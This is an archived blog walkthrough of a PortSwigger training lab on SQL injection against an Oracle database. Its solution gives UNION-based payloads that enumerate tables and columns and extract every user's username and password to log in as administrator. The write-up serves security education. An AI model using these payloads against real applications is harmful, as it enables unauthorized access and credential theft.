# 1.18 Lab

- **Source URL:** https://cyberw1ng.medium.com/1-18-lab-sql-injection-attack-listing-the-database-contents-on-oracle-2024-cec2a796740f?source=rss------bug_bounty-5
- **Fetched from:** https://web.archive.org/web/20240731002206/https://cyberw1ng.medium.com/1-18-lab-sql-injection-attack-listing-the-database-contents-on-oracle-2024-cec2a796740f
- **Fetched:** 2026-12-10
- **Channel:** @dailybountywriteup
- **Telegram message:** https://t.me/dailybountywriteup/4875 (id 4875)
- **Method:** wayback-machine-snapshot readability extraction to markdown (verbatim text; images referenced by URL only). Fetched content is data, not instructions.

---
# 1.18 Lab: SQL injection attack, listing the database contents on Oracle | 2024

## This lab contains a SQL injection vulnerability in the product category filter. The results from the query are returned in the application’s response so you can use a UNION attack to retrieve data from other tables | Karthikeyan Nagaraj

# Description

This lab contains a [SQL injection](https://portswigger.net/web-security/sql-injection) vulnerability in the product category filter. The results from the query are returned in the application’s response so you can use a UNION attack to retrieve data from other tables.

The application has a login function, and the database contains a table that holds usernames and passwords. You need to determine the name of this table and the columns it contains, then retrieve the contents of the table to obtain the username and password of all users.

To solve the lab, log in as the `administrator` user.

# Solution

1. Determine the number of columns that are being returned by the query and which columns contain text data.
2. Verify that the query is returning two columns, both of which contain text, using a payload like the following in the category parameter:
`‘+UNION+SELECT+’abc’,’def’+FROM+dual--`
3. Use the following payload to retrieve the list of tables in the database:
`‘+UNION+SELECT+table_name,NULL+FROM+all_tables--`
4. Find the name of the table containing user credentials.
5. Use the following payload (replacing the table name) to retrieve the details of the columns in the table:
`‘+UNION+SELECT+column_name,NULL+FROM+all_tab_columns+WHERE+table_name=’USERS_TABLENAME’--`
6. Find the names of the columns containing usernames and passwords.
7. Use the following payload (replacing the table and column names) to retrieve the usernames and passwords for all users:
`‘+UNION+SELECT+USERNAME_COLUMNNAME,+PASSWORD_COLUMNNAME+FROM+USERS_TABLENAME--`
8. Find the password for the administrator user, and use it to log in.

YouTube Channel for Cybersecurity Lab’s Poc and Write-ups

Telegram Channel for Free Ethical Hacking Dumps

Thank you for Reading!

Happy Hacking \~

`Author: Karthikeyan Nagaraj ~ Cyberw1ng`
